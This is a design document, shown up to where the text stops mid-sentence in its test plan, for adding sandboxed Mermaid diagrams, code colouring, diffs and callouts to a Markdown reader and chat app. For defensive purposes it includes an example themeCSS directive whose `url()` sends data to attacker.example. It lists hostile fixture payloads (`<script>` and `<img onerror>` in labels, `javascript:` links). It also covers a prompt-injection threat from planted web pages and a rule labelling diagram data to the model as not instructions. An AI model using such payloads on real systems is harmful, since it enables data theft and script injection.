# Rich Markdown blocks: diagrams, coloured code, diffs and callouts

Date: 2026-11-28 · Branch: `feat/rich-markdown` (worktree `.claude/worktrees/rich-markdown`, from `development` 9d5d4f4)

## 1. Intent

The owner reads architecture documents written in Markdown: flowcharts and sequence diagrams in
```` ```mermaid ```` fences, lots of tables, code and inline `code`. Today Natural Reader shows every fence
as grey monospace text, so a document built around four diagrams reads as four walls of `A --> B`. The owner
wants these documents to read the way they do in VS Code's Markdown preview or on GitHub:

- Mermaid fences drawn as diagrams;
- code fences coloured by language;
- ```` ```diff ```` fences with green added lines and red removed lines;
- GitHub-style callouts (`> [!NOTE]`, `> [!WARNING]` …) as coloured boxes.

The same rendering goes into chat replies, and the chat agent must write diagrams that actually draw. When one
doesn't, the person gets a **Fix diagram** button (owner's choice over automatic repair).

Safety is a hard requirement. In the owner's words: "this has to be bug free". Documents can be shared
between people in a project, and chat replies come from a model that a planted web page can steer. So a
diagram is untrusted input everywhere.

## 2. Where Markdown is shown (all three get this work)

| Surface | File | Opened by | Special constraints |
|---|---|---|---|
| `.md` reader | `src/components/MarkdownPageRenderer.jsx` | Header upload button (`Header.jsx:299`, its hidden input at :305), project Docs tab "Upload files" (`src/components/projects/ProjectDocsTab.jsx:167`), Markdown folder workspace | Read-aloud block highlight keyed on `node.position.start.offset` → `pageData.blockOffsets`; paginated by top-level block; **today rebuilds every block on each read-aloud sentence** (5.6) |
| PDF's converted Markdown | `src/components/MarkdownReader.jsx` | the Markdown / side-by-side toggle in `PdfViewer.jsx` | docling output; rarely has fences, but must render them the same way |
| Chat replies | `AssistantMarkdown` in `src/components/ChatView.jsx:1072` | the chat panel | streams token by token; the `components` object is memoised and must stay stable (a new one remounts the reply each token); two plugin lists (`PLAIN_PLUGINS`, and the citation list at `ChatView.jsx:1086`); `message.status` is `'streaming'`, `'aborted'`, `'error'` or complete, and can be `'streaming'` while `isStreamingNow` is false (generating outside this tab, `ChatView.jsx:1481`); replies never load remote pictures (`ChatView.jsx:1095`) |

Not in scope: Talk and phone (spoken: `SPOKEN_RULE`/`PHONE_RULE` in `server/chat/prompt.py` already forbid
markdown), the Chrome extension. The one exception is the shared speech-text rule for callouts (5.5), which
the phone's Python port must mirror so their shared test cases stay equal.

## 3. Goals, non-goals, anti-goals

**Goals**

- G1. Mermaid fences draw as diagrams on all three surfaces, for every diagram type Mermaid 12.4 ships. The
  constructs in the owner's sample must draw correctly: `flowchart TB/LR`, `subgraph … end`, `["…<br/>…"]`
  labels, `&amp;`, `[("cylinder")]`, `-->|"label"|`, `-.->`, `<-->`, `sequenceDiagram` with `actor`,
  `participant X as Y`, `alt/else/end`, `Note over A,B: …<br/>…`, `->>`, `-->>`.
- G2. Code fences coloured by language, in light and dark, with a language label and a Copy button.
- G3. `diff` (and `patch`) fences coloured per line.
- G4. GitHub callouts: `NOTE`, `TIP`, `IMPORTANT`, `WARNING`, `CAUTION`, each with its colour, icon and title.
  Read-aloud says the title ("Warning: …"), never "[!WARNING]".
- G5. Inline `code` gets its pill back on all three surfaces (bug: section 5.1).
- G6. The chat agent (text chat only) is told how to write Mermaid that draws. A diagram that fails shows its
  source and the error. In chat it also shows a **Fix diagram** button that sends the error back as a new turn.
- G7. A repeatable check that reports how many model-written diagrams parse, per model.
- G8. An admin switch for diagram label style (plain-SVG, the default, or HTML), with a `.env` variable as the
  deployer's starting value and a warning in the console that HTML labels may not show on iPhone or in Safari
  (6.6).

**Non-goals** (each was considered and left out)

- Math (`$…$`, `$$…$$`). Mermaid 12 bundles KaTeX for math inside labels, but Markdown math isn't asked for.
- Interactive diagrams: clicks, links, tooltips, pan and zoom. Diagrams show as images (section 6.2), so text
  in them can't be selected or found with Ctrl+F. **Show source** gives you the text instead.
- Editing diagrams, exporting them as SVG or PNG, line numbers, word-level diff highlighting, custom callout
  titles (GitHub has none), callouts nested inside other blocks (GitHub draws only top-level ones).
- Rendering on the server, or through a public service (mermaid.ink, Kroki).

**Anti-goals** (failures even if everything "works")

- Any diagram, document or reply able to run code in the app's page, or cause a request to anywhere except
  this app's own `/mermaid/` files.
- Loading anything from a CDN or any outside host. Deployers self-host. No domain or host is hardcoded
  (`feedback_oss_no_hardcoding`).
- Mermaid's 5.7 MB file loading on a page that has no diagram.
- The read-aloud highlight landing on the wrong block, or a chat reply remounting on each streamed token.
- A blank box where a diagram should be. Failure always shows the source and the reason.
- Text a model wrote reaching the model again as the person's own words. A planted page can steer what a reply
  contains, and the person's turn carries their authority (6.5, Fix diagram).
- Any change to the chunk and page layout the server copies from the reader (`server/services/extract.py:3-8`).
  Citations jump to pages by that layout.

## 4. Approaches considered

**Diagrams**

- A. Mermaid runs in the app page in `strict` mode with style directives locked. Least work. Safety then rests
  on Mermaid's own sanitiser, which has needed XSS fixes before. Chat would have had to stay without diagrams.
- **B. Sandboxed renderer, image display (chosen by the owner).** Mermaid runs in a sandboxed, network-less
  frame. The drawing comes back as text and is shown as an `<img>`. Two independent walls (section 6). Costs
  frame plumbing and one 1.7 MB (gzipped) download the first time a diagram appears in a session.
- C. Server-side rendering (mermaid-cli + headless Chrome in the backend image) or a public rendering service.
  Dropped. The first adds Chrome to the container and still needs the SVG sanitised. The second sends the
  owner's documents to a third party.

**Code colouring**

- **lowlight (highlight.js grammars, returns a syntax tree; chosen).** Synchronous, so a streaming chat reply
  never flashes plain and then coloured. Small with a chosen language set. Its tree turns into React elements
  through `hast-util-to-jsx-runtime` (already used by react-markdown), so no `dangerouslySetInnerHTML`
  anywhere. (I believe VS Code's own Markdown preview also uses highlight.js. Not checked.)
- Shiki: VS Code's exact grammars, but async (plain first, colour a moment later) and heavier. Dropped for
  streaming chat.
- Prism / refractor: similar to lowlight, no advantage here.

**Broken diagram in chat**: owner chose a **Fix diagram button**. Rejected: silent automatic repair, which
costs a model call and changes the reply after it's been read.

## 5. Shared code-block layer

### 5.1 The inline-code bug, and the fix that shapes this layer

All three renderers override `code` as `({ inline, children }) => inline ? pill : plain`. react-markdown 10
never passes `inline`. Verified: the word is absent from `node_modules/react-markdown/lib/index.js`, v10.1.0.
So every inline snippet renders as block-style plain monospace with no pill.

The fix: the `pre` override owns block code entirely. It reads the language and text from its `node` prop (the
hast `pre` element, whose child is the `code` element with `className: ['language-xxx']`) and does not render
`children`. The `code` override is then reached only for inline code and always renders the pill.

### 5.2 `CodeBlock`

One component, used by all three `pre` overrides:

- Inputs: `language` (lowercased, from `language-xxx`; empty if none), `code` (text, trailing newline removed),
  `darkMode`, `surface` (`'reader' | 'pdf' | 'chat'`), `complete` (false while a chat reply streams; always true
  in the readers), `onFixDiagram` (chat only), and pass-through wrapper props. `MarkdownPageRenderer` must
  keep putting `data-block-index` on the outer element, using the same offset logic as today
  (`MarkdownPageRenderer.jsx:96-109`).
- Routing: `mermaid` → `MermaidDiagram` (section 6); `diff` or `patch` → diff view (5.4); anything else →
  highlighted code (5.3).
- Header row: language label (display name, e.g. "Python"; none if no language), and a Copy button.
  `navigator.clipboard` exists only in secure contexts (https or localhost). On a plain-http LAN deployment,
  fall back to selecting the block's text with a "Press Ctrl+C" hint, so the button never silently does nothing.

### 5.3 Highlighted code

- `lowlight` with a fixed, registered language set, no auto-detection (wrong guesses, and cost). At least:
  bash/shell/sh/zsh/console, python/py, javascript/js/jsx, typescript/ts/tsx, json, yaml/yml, sql, html/xml,
  css, markdown/md, ini/toml, dockerfile, nginx, go, rust, java, c, cpp, csharp, plaintext/text.
  An unknown language renders plain, with its name still shown in the label.
- Output: lowlight's hast → `toJsxRuntime` → React elements. No `dangerouslySetInnerHTML`.
- Colours: token classes styled with a palette modelled on VS Code's Default Light+ and Dark+ themes
  (keywords blue, strings brick or orange, comments green, numbers, functions, types). Every token colour must
  pass WCAG AA (4.5:1) against its block background in both themes.
- Blocks over 100 KB render plain (cost guard).
- Chat: highlighting is memoised on the code text, so a streaming reply re-highlights only the growing block.

### 5.4 Diff view

Lines are classified by their first characters: `+` (not `+++`) added, `-` (not `---`) removed, `@@` hunk
header, `diff `/`index `/`+++`/`---` file header, anything else context. Each line is a full-width row with its
own background, and rows stretch to the widest line so the colour survives horizontal scrolling. No syntax
colouring inside diff lines.

### 5.5 Callouts

- One detection function, `detectCallout(blockquoteNode)` in `src/utils/callouts.js`, used by both the remark
  plugin and read-aloud segmentation, so the two can never disagree.
- Rule (GitHub's): a top-level blockquote whose first paragraph begins with `[!NOTE]`, `[!TIP]`,
  `[!IMPORTANT]`, `[!WARNING]` or `[!CAUTION]` (any case), with the marker alone on its first line. Anything
  else (unknown word, text after the marker on the same line, nested) stays a normal blockquote.
- Remark plugin `remarkCallouts`: marks the blockquote (`data.hProperties['data-callout'] = 'note'` etc.) and
  removes the marker and its line break from the first text node. It must not touch `position`, because the
  reader's highlight depends on the blockquote's start offset.
- Rendering: each surface's `blockquote` override checks `data-callout` and draws the callout: coloured left
  border and tint, lucide icon, title (Note, Tip, Important, Warning, Caution). The reader keeps its
  `data-block-index` and highlight ring on the callout's outer element.
- Read-aloud in the readers (`src/utils/segmentation.js`): a callout block's `plain` stays exactly as today.
  `chunkLayout` builds chunk text from `plain` (`segmentation.js:135`), and the server copies that layout
  (`server/services/extract.py:3-8`), so changing it would let client and server drift with no failing test.
  Only the spoken text changes: the callout's first sentence has its `[!TYPE]` marker replaced by "Note:"
  (etc.).
  - The sentence count can't change, because `[!NOTE]` holds no sentence break (`splitSentences` breaks only
    after `.!?` followed by space).
  - So pagination (by sentence count) and `paragraphMap` stay identical.
  - A test pins `chunkLayout` output for a callout document before and after the change, and a callout case is
    added to the shared fixtures in `server/tests/fixtures/segmentation/` so both sides are pinned.
- Read-aloud in chat (Speak button and audio download, `markdownToSpeech`): today it strips `>` but would say
  "[!WARNING]". Add the same marker → title rule there, and in its Python port `server/phone/sentences.py`
  (ported "rule for rule"), with a shared case in `src/lib/speech/shared.cases.test.js`.
- Added to **every** plugin list: the reader, the PDF Markdown view, and both chat lists. `PLAIN_PLUGINS`
  becomes `[remarkGfm, remarkCallouts]`, and the citation branch becomes
  `[remarkGfm, remarkCallouts, [remarkCitations, …]]`. Both stay memoised as today.

### 5.6 Reader stability (a prerequisite)

`MarkdownPageRenderer` builds its component set inside the render: `wrapBlock` returns a new component per
call (`MarkdownPageRenderer.jsx:60`), and `components` and `pre` are recreated each render (:79, :96). React
treats a new component type as a different component, so every read-aloud sentence change today unmounts and
remounts every block on the page. With diagrams that would mean a flicker per sentence: images re-created,
Show source and full-size state lost, viewport watchers re-armed.

Before adding the new blocks, make the reader's components stable. Build them once per
`darkMode`/`pageData`, and let the active block reach the blocks through a context or ref instead of a
closure. A test proves a code block and a diagram keep the same DOM node across a sentence change.
`MarkdownReader` has no read-aloud state, but its `components` must be stable the same way.

## 6. Diagrams: the sandboxed renderer

### 6.1 Facts this rests on (verified 2026-11-28 from the mermaid 12.4.0 package)

- `dist/mermaid.min.js` is a classic script, not a module (5,756,654 bytes; 1,658,935 gzipped at -9). It ends
  with `globalThis["mermaid"] = …default`.
- Defaults: `securityLevel: "strict"`, `maxTextSize: 50000`, `maxEdges: 500`. The default `secure` list
  (keys a `%%{init}%%` directive may not change) is only `secure, securityLevel, startOnLoad, maxTextSize,
  suppressErrorRendering, maxEdges`.
- So a directive can set `themeCSS`, `fontFamily` and `themeVariables`. `sanitizeCss` only checks that braces
  balance, so `%%{init: {"themeCSS": ".node{background:url(https://attacker.example/?d=…)}"}}%%` passes.
  Locking these keys is required (6.3), even though walls 1 and 2 would also stop the fetch.
- Licence MIT; lowlight 3.3.0 MIT; highlight.js BSD-3-Clause.
- Production serving (sample `docs/sample_configs/chat.example.com.sample`): nginx serves `dist/`, and the page
  gets `Content-Security-Policy: img-src 'self' data: blob:`. So `blob:` images are allowed. There is no
  `X-Frame-Options` and no `frame-src`.
- `vite.config.js` already has a pattern for shipping `node_modules` files at a fixed path: the `vadFiles()`
  plugin serves them in dev and emits them into the build.

### 6.2 The two walls

1. **Drawing happens in a renderer frame that can't reach the app or the network.**
   - `<iframe sandbox="allow-scripts" src="/mermaid/frame-<hash>.html">`, with no `allow-same-origin`. The frame gets an
     opaque origin, so it can't read the app's cookies, storage or DOM, and no popups, forms or top navigation.
   - `frame.html` carries
     `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'self'; style-src 'unsafe-inline'">`
     and `<meta http-equiv="x-dns-prefetch-control" content="off">`. That means no fetch, XHR, WebSocket, image,
     font or CSS `url()` loads, no inline scripts or `eval`, and no DNS prefetch.
   - It loads `/mermaid/mermaid-12.4.0.min.js` (version in the name) and `/mermaid/frame-<hash>.js` (ours, small,
     classic script; hash of its bytes). The frame page's own name is a hash of its content, which includes both
     script names, and the app gets it as a build-time constant. So no cache can serve a stale frame or pair a frame
     with a script that is gone, and no proxy cache rule is needed.
   - Why the drawing must happen inside the frame: Mermaid inserts the drawing into its own document to
     measure label text. Any `url()` would fire there, so only the frame's policy can stop it.
2. **Showing happens as an image.** The frame returns the SVG as a string. The app wraps it in a
   `Blob(type: image/svg+xml)` and shows `<img src="blob:…">`. Browsers never run scripts in an SVG shown as an
   image and never load outside resources for it. The app never parses diagram SVG into its own DOM.
   - **The wall covers `<img>` display only.** A `blob:` URL carries the app's own origin, so a person can open
     a drawn diagram as a top-level page ("Open image in new tab", or pasting the address), and then the SVG runs
     as a same-origin document, outside the wall. So the frame makes its own output inert before posting it
     (`finishSvg` and `makeInert` in `frame.js`). Mermaid's string is HTML serialisation, so it is parsed as HTML
     and written out as XML; then that XML is parsed **as image/svg+xml, the parse an opened page makes**, and the
     rules run on that parse, matching elements and attributes by namespace and local name. (The HTML parse keeps
     `<foo:script>` and `foo:href` as plain names, which the XML parse then binds to the XHTML, SVG or XLink
     namespace.)
     - Removed: `script` in any namespace and the other loaders (`iframe`, `frame`, `object`, `embed`, `link`,
       `meta`, `base`, …); `template`, whose content sits outside the tree the rules walk; any element outside
       SVG, and HTML outside a `<foreignObject>`; an animation aimed at an address; every `on*` attribute; every
       `href`, in any namespace, that isn't a `#fragment`; HTML address attributes (`src`, `srcset`, …);
       `xml:base` and every other attribute in a namespace other than none, XLink and XMLNS, except exactly
       `xml:space` (the XML namespace, local name `space`), which gitGraph branch names with repeated spaces
       carry: it addresses nothing, so it stays.
     - CSS, in `<style>` text and in every attribute: escapes are decoded first, and every `url()` that isn't a
       plain `#fragment` is removed, as are `@import`, `image-set()`, `cross-fade()`, `image()`, `src()` and
       `expression()`. Comments and strings are not stripped first, because a pattern can't find their ends the
       way the browser does (`url(#a/*)` is not a comment opener to the browser), so a `url(` inside either is
       removed too. The decoded, analysed text is what is written back. Each `<style>` becomes one text node,
       built from its own text only, which is what the browser builds the stylesheet from.
     - Kept: `url(#marker)`, gradients, clip paths, `<use href="#x">`, and `<foreignObject>` with its HTML (HTML
       labels need it; its contents get the same rules).
     - Fail closed: the text that leaves is parsed again and checked by separate code (`findActive`). If it finds
       anything, or a second pass would still change the text, the frame posts the error "This diagram could not be
       made safe to show." instead of the drawing.

     What was proved, and no more: each case below, opened as a page in Chromium 159, Firefox 159 and WebKit 27.2,
     made 0 requests to the outside host, left `__pwned` unset, and still drew (Task 13 fix round, W1 redo). The
     cases are the security review's (fake comments hidden in fragment `url()`s from `classDef` and `style` in
     state, class and block-beta diagrams; `/*` in a string or after an escaped slash; a `<style>` in a
     foreignObject; `<foo:script>` under the XHTML and the SVG namespace; `foo:href` under XLink; an element
     splitting a `url(` or an `@import` inside `<style>`; `xml:base`), ten more of our own, and every drawn
     diagram of the hostile set (36, the review's three included). §8 says what that does not cover.

The parent page's own production policy (`img-src 'self' data: blob:`) is a third, deployment-dependent
layer. The design must not rely on it.

### 6.3 Frame behaviour (`public/mermaid/frame.js` or emitted by the plugin; builder's call)

- On load: `mermaid.initialize({ startOnLoad: false, securityLevel: 'strict', theme, fontFamily: <fixed>,
  secure: [<defaults>, 'theme', 'themeVariables', 'themeCSS', 'fontFamily', 'altFontFamily', 'darkMode',
  'htmlLabels'] })`. Then post `{type: 'ready'}` to the parent.
- Messages are accepted only from the app's own page (`event.source === window.parent`). Another frame on the
  page can't make it draw.
- On `{type: 'render', id, text, theme}`: render with `mermaid.render(<unique non-numeric id>, text)`, one at a
  time (queue: concurrent renders interfere). After render:
  - set explicit pixel `width`/`height` on the SVG root from its `viewBox`. An SVG with `width="100%"` shown as
    an image gets the browser's default 300×150 size.
  - remove any leftover error node Mermaid inserts into the body.
  - post `{type: 'result', id, svg, width, height}` or `{type: 'error', id, message}`.
- The frame stays laid out (off-screen, fixed size, `visibility: hidden`), never `display: none`. Label
  measurement breaks in an undisplayed document.
- Labels: **plain-SVG labels by default** (`htmlLabels: false`). iPhone and Safari must work (owner,
  2026-11-28), every iPhone browser is WebKit, and WebKit is the weakest at HTML labels (`foreignObject`)
  inside an SVG shown as an image.
  - An admin can switch the deployment to HTML labels (6.6). The frame applies the value it receives with each
    render request, at the top level and in each diagram's own config where Mermaid reads it (e.g.
    `flowchart.htmlLabels`).
  - The value is locked in `secure`, so a diagram's directive can never change it; only the admin's setting
    can.
  - Measured (10): plain-SVG labels draw every construct of the owner's sample (`<br/>` breaks, `&amp;`,
    subgraphs, cylinder, dashed edges, `alt/else`, two-line notes) as an `<img>` in Chromium.
  - If a fixture construct doesn't draw correctly with plain labels, stop and report it. The app never falls
    back to HTML labels by itself.

### 6.4 App side (`src/utils/mermaidRenderer.js`, `src/components/markdown/MermaidDiagram.jsx`)

- **One renderer frame per tab**, created lazily the first time a diagram mounts. Mermaid's file is
  downloaded only then.
- **Message checks:** a message is accepted only if `event.source === frame.contentWindow`; origin can't be
  checked, it is `"null"`. Its fields must have the expected types: `svg` a string ≤ 5 MB, `message` a string
  cut to 500 characters, `width`/`height` finite numbers clamped to 1…20000. Anything else is ignored.
  Messages to the frame use target origin `'*'` (an opaque origin can't be named). They carry only diagram text
  the page already shows.
- **Requests:** queued one at a time, each with its own id. Timeout 15 s: a timed-out render shows an error,
  and the frame is torn down and rebuilt, since it may be hung. If the frame fires a second `load` event (it
  navigated), it is torn down too.
- **Cache:** results kept in an LRU keyed by `theme + label mode + text`, capped by entries (about 50) and total
  size (20 MB; measured drawings are 33–73 KB). Page flips, re-mounts and chat re-renders don't redraw.
- **`MermaidDiagram` states:**
  - *Waiting* (chat reply still being written, `complete === false`): show the source as plain code with
    "Diagram draws when the reply finishes". `complete` is `message.status !== 'streaming'`, not
    `!isStreamingNow`. A reply generating outside this tab has `status === 'streaming'` while `isStreamingNow`
    is false. A stopped (`'aborted'`) or failed (`'error'`) reply counts as complete: its closed fences draw,
    and a fence it was cut off in fails with the normal error display.
  - *Drawing*: placeholder with a minimum height, "Drawing diagram…". Starts only when the block is near the
    viewport (IntersectionObserver), so a long chat history doesn't draw everything at once.
  - *Drawn*: `<figure>` with the `<img>` (`max-width: 100%`, `height: auto`), alt text from the diagram's
    `accTitle`/`accDescr` if present, else "Diagram (flowchart)" etc. Toolbar: **Show source** (toggles the
    highlighted source below) and **Open full size** (an overlay at natural size, scrollable, Escape or click
    outside closes). Object URLs are revoked on unmount and on re-render.
  - *Failed*: the error message (as text), then the source. In chat, also **Fix diagram** (6.5).
- **Theme:** `darkMode` picks Mermaid `default` or `dark`. Changing it redraws, from cache when possible.
- **Read-aloud:** unchanged. Code blocks, diagrams included, have no sentences (`segmentation.js:58`).
  Pagination keeps a fence whole, because pages end on top-level block boundaries (`segmentation.js:66-67`).
- **Chat picture rule:** the `<img>` shows a `blob:` URL the app made from a locally drawn SVG, never an
  address from the reply, so it keeps the purpose of `ChatView.jsx:1095-1098`.

### 6.5 Chat: writing diagrams that draw, and fixing the ones that don't

- **Prompt rule.** `server/chat/prompt.py` gets a `DIAGRAM_RULE`, appended by `system_rules` when neither
  `spoken` nor `phone` is set. It says when a diagram helps, a ```` ```mermaid ```` fence, and the syntax rules
  that small models break most:
  - start with the diagram type (`flowchart TD`, `sequenceDiagram`, …);
  - plain ids (letters, digits, underscores);
  - every label in double quotes (`A["Sign-in (Google)"]`);
  - `<br/>` for line breaks;
  - never `end` as an id;
  - no `%%{init}%%` (it is ignored);
  - keep it small (about 30 nodes).

  Tests in `server/tests/test_chat_prompt.py` cover present, absent-when-spoken and absent-on-phone.
- **Fix diagram button.**
  - **When it appears:** on a failed diagram in the **latest** assistant reply, only when that reply's status is
    complete (not streaming, stopped or failed) and no turn is streaming. Failed diagrams in older or stopped
    replies show the error and source, with no button.
  - **What the person's turn says:** a fixed app sentence and nothing else, "Fix the diagram that didn't draw
    in your last reply." It contains no model-written text. Mermaid's error messages quote the source, so
    neither the source nor the error goes into the person's words.
  - **How the details travel:** as a structured field, following the `context.web` precedent
    (`useChatEngine.js:522-624` → `ContextIn.web`, `server/routers/chat_turns.py:99-107`). It is sent as
    `options.diagramFix = {source, error}` and becomes `context.diagram_fix`, with a Pydantic model capping
    `source` at 20,000 and `error` at 1,000 characters.
  - **What the server does with it:** puts both into the turn as data, inside a tag passed through the
    existing `fence()` (`server/chat/prompt.py:64`). One line marks it as the app's report of a diagram that
    failed to draw, to be corrected, and says it is not instructions.
  - **Tests:** pytest for the schema caps, fencing, and the data label. Vitest for the visible text containing
    no source or error.
  - The handler reaches `AssistantMarkdown` through a ref (like `openCitationRef`), so the memoised
    `components` stay stable.
- **Measuring (G7).** `scripts/diagram-check/`: sends a fixed set of about ten diagram-worthy prompts through
  the app's own chat path (the real system prompt) to a chosen model. It pulls every mermaid fence from the
  replies, runs Mermaid's parser on each, and prints parsed / total per model. It parses under Node + jsdom if
  Mermaid's parser runs there; otherwise it uses a headless browser loading `frame.html`. Builder verifies
  which. Models per the eval rule: cloud models (OpenRouter / `ollama:*-cloud`) plus one final local
  `gemma4:e4b` run. Ollama cloud credit has been out since 2026-11-18, so check before relying on it.

### 6.6 Label style switch (admin console + `.env`)

The owner asked for this on 2026-11-28. It follows the console's one row pattern
(`server/services/console_settings.py:1-15`): the console's value wins, then the env var, then the built-in
default.

- **Setting.** `diagram_html_labels` (boolean), added to the existing `deployment` section
  (`server/services/deployment_settings.py`, `SECTION`).
  - Env var `DIAGRAM_HTML_LABELS` (`true/1/yes`, `false/0/no`). Default `false`.
  - Parsers copied from `docling_limits.py:78-90` (`_switch` takes only a real bool; `_switch_env` takes the
    words above). An invalid env value is a warning once and is ignored, as for every setting.
  - The admin API needs no new route. `_SECTIONS` (`server/routers/admin.py:1235-1239`) already serves the
    `deployment` section via `GET/PUT /v1/admin/settings/deployment`.
- **Console.** `src/components/admin/DeploymentSection.jsx` gets a switch row, copied from `switchRow` in
  `DocumentsSection.jsx:78-95`, inside a `SettingRow` with its source line ("Set here / From the server setting
  DIAGRAM_HTML_LABELS / The default") and reset.
  - Label: "Diagram labels as HTML".
  - Help line, always shown: "Off draws labels as plain SVG text, which works everywhere. On uses HTML labels,
    which can wrap long text better but **may show blank or cut-off labels on iPhone and in Safari**."
  - When the switch is on, the help line shows as a warning (amber), not muted text.
- **Browsers.** New `GET /v1/settings/diagrams` in `server/routers/settings.py` (signed-in users, like `/helper`
  at :35) returns `{"html_labels": bool}`.
  - A fetch-only hook (pattern: `src/hooks/useConvertLimits.js`, called from `App.jsx`) hands the value to the
    renderer module (`mermaidRenderer.setLabelMode`). Components read it there instead of through props, so no
    memoised `components` object changes.
  - Render requests carry `htmlLabels`. Renders wait for the value (at most 2 s, then plain) so a page doesn't
    draw twice.
  - A change made in the console applies to a browser on its next page load.
- **Safety.** Unchanged. HTML labels are drawn by Mermaid in strict mode (DOMPurify on label HTML) inside the
  sandboxed frame, and shown only inside an `<img>`. Wall 2 holds for `foreignObject` content as it does for
  SVG text.
- **Docs.**
  - `.env.example`, next to `TZ` (:189-192), with the console-overrides-env note.
  - The Deployment section text in README.md:498, docs/ARCHITECTURE.md:227, docs/USER_GUIDE.md (~745),
    docs/DEPLOYMENT.md and docs/TESTING.md:354.
- **Tests.**
  - pytest: `test_deployment_settings.py` and `test_admin_settings.py` cover console > env > default, an
    invalid env value, PUT refusing a non-bool, and reset. A route test covers `/v1/settings/diagrams` needing
    sign-in and returning the resolved value.
  - Vitest: `DeploymentSection.test.jsx` covers the switch, the warning shown when on, the source line, and
    reset.
  - Renderer test: the request carries the mode, and the cache keys on it.

## 7. Dependencies and build

- Add `mermaid@12.4.0` (pinned), `lowlight@^3.3.0`, and declare the transitive ones we import directly
  (`hast-util-to-jsx-runtime`, `hast-util-to-string`, `unist-util-visit`).
- Extend the `vadFiles()` pattern (or add a sibling plugin) so `/mermaid/mermaid-12.4.0.min.js`,
  `/mermaid/frame-<hash>.html` and `/mermaid/frame-<hash>.js` are served in dev and emitted into `dist/`
  (`vite.mermaid.js`). Mermaid must not
  enter any Vite chunk. `vite build` output is checked for that, and the main-bundle growth from lowlight is
  reported.
- Docs: README feature list, CHANGELOG, and a note in `docs/sample_configs/chat.example.com.sample`.
  - `/mermaid/` must be served (`location /` already does this).
  - Recommend `gzip_types` covering `application/javascript` for the 5.7 MB file. No config change is
    required to work.

## 8. Residual risks (stated, not hidden)

- **Both walls must fail before anything leaks, and even then the reach is limited.** A Mermaid bug that runs
  script inside the frame also needs a CSP bypass (no inline or eval, only scripts from this app's own origin). If both happened, a
  script in the shared frame could read other diagrams' text sent to it, and could try to leak it by
  navigating the frame itself or by WebRTC, neither of which CSP covers. The frame-navigation check (6.4)
  closes the first after the fact, not before. Accepted, because it needs two independent bugs.
- **A pathological diagram can freeze the tab** for as long as Mermaid's layout runs. Sandboxed frames may share
  the page's process. The locked `maxTextSize`/`maxEdges` bound it, and the timeout rebuilds the frame
  afterwards, but nothing can interrupt synchronous layout.
- **`'self'` in a sandboxed frame's CSP.** Browsers are believed to match `'self'` against the frame URL's
  origin even though the document's origin is opaque. Not verified. If Chrome or Firefox doesn't, the scripts
  fail to load: a visible failure, not a silent hole. The fallback is a `srcdoc` frame whose CSP names the two
  script URLs exactly, built at run time from `location.origin` (no hardcoded host).
- **Style statements in state, class and block-beta diagrams carry `url()`.** `classDef` and `style` are not config
  keys, so the locked keys can't stop them: Mermaid writes the `url()` into the drawing's `<style>` text and into
  elements' `style` attributes. While Mermaid draws, the frame's CSP blocks the load (Chromium logs these as
  `csp`-blocked attempts from the frame; nothing leaves the machine). `makeInert` then removes the `url()` from
  the output, in every shape that was tried (§6.2).
- **The open-as-page path.** With no `makeInert`, a diagram opened as a page loaded the `url()`s (requests to the
  outside host in all three engines). Its first version stripped CSS comments with a pattern and matched names on
  the HTML parse; a security review got past it: fake comments hidden in fragment `url()`s (reachable from ordinary
  `classDef` and `style` statements) loaded outside addresses, and a `<foo:script>` ran with the app's origin, in
  all three engines. After the redo, none of the cases tried makes a request from the opened page (§6.2). The one
  thing that stays inert by design: `click … href` links come out as plain shapes, because every non-`#` `<a href>`
  is removed.
- **`makeInert` is a pattern sanitiser, checked against one parser model.** Its CSS rules are regular expressions
  over escape-decoded text, not a CSS parser. Its element and attribute rules were checked against the browser's
  XML parse of image/svg+xml (Chromium 159, Firefox 159, WebKit 27.2, and jsdom in the unit tests). A construct
  that some browser treats as a fetch and the rules don't name, or a parser that binds names differently, could
  still get through. What limits it: CSS names are removed wherever they appear, even inside comments and strings
  (over-removal, never skipping); a fail-closed check runs on a fresh parse of the exact text that
  leaves, and a drawing it flags is refused, not posted. That check shares `makeInert`'s name lists, escape
  decoder and fragment pattern, so a mistake in those is in both. What is independent is the second parse and the
  second pass, which must change nothing. The gap is only the opened-as-page path: shown as an
  `<img>`, a drawing still loads and runs nothing (wall 2), whatever `makeInert` misses.
- **Memory on a phone.** Measured on WebKit (WPE) at 375 px, DPR 2: the frame's share is about 132 MB (range
  88 to 185; over 100 MB in 3 of 4 runs). Removing the iframe returned only 7 to 17 MB after 120 s, so the memory
  stays in the process. A long, diagram-heavy document may therefore make Safari on an iPhone reload the tab.
  Remedies, if it happens: a slimmer Mermaid build, or fewer live diagrams at once. A check on a real iPhone is on
  the owner's pre-merge list. (Source: the walk report, "Memory re-measure".)
- **Browser bugs in SVG-as-image isolation** are outside our control. Wall 1 still holds.

## 9. Proof

**Unit (Vitest).** Mermaid is mocked here, so these prove plumbing, not drawing.

- block vs inline code on all three surfaces (pill present inline, not on blocks)
- `CodeBlock` routing; lowlight output becomes elements, and a test fails if `dangerouslySetInnerHTML`
  appears in the markdown components
- diff line classes
- `detectCallout`: the five types, case, marker not alone, unknown word, nested
- segmentation: "Warning: …" sentences, `paragraphMap` alignment around a callout
- renderer client: wrong `source` ignored, bad types ignored, size limits, queue order, unique ids, timeout
  rebuild, navigation rebuild
- `MermaidDiagram` states, including "no render while streaming" and Fix diagram sending the error and source
- reader `data-block-index` still on code blocks and callouts
- chat `components` identity stable across streamed tokens

**Backend (pytest, `TEST_DATABASE_URL` on scratch, never the live DB):** the prompt rule tests.

**Fixtures** (committed, neutral content):

- `rich-markdown-sample.md`: every G1 construct (same shapes as the owner's private sample, which must not be
  copied or committed), each listed language, a diff, all five callouts, inline code, a table.
- `hostile-mermaid.md`:
  - `themeCSS`/`fontFamily` directives with `url(https://attacker.invalid/…)` and `@import`;
  - `<img onerror>` and `<script>` in labels;
  - `click A href "javascript:…"` and `click … call`;
  - `<foreignObject>` and `<style>` tricks in labels;
  - a 60k-character diagram and a 600-edge diagram;
  - historic Mermaid XSS payload shapes from its advisories.

**Real-browser walk** (dev app). Chrome, Firefox, and WebKit (Safari's engine, the one every iPhone browser
uses). Use Playwright's WebKit build on this Linux machine if it installs. If it doesn't, say so, and the owner
checks steps 1 and 4 on a real iPhone before merge; that is named as an open gap, not skipped. Include a
phone-width viewport (the app's mobile layout): a wide flowchart scales down, and Open full size lets you scroll
it. Start from the controls a person uses:

1. Open `rich-markdown-sample.md` with the Header upload button. All diagrams draw; `<br/>` lines break; code
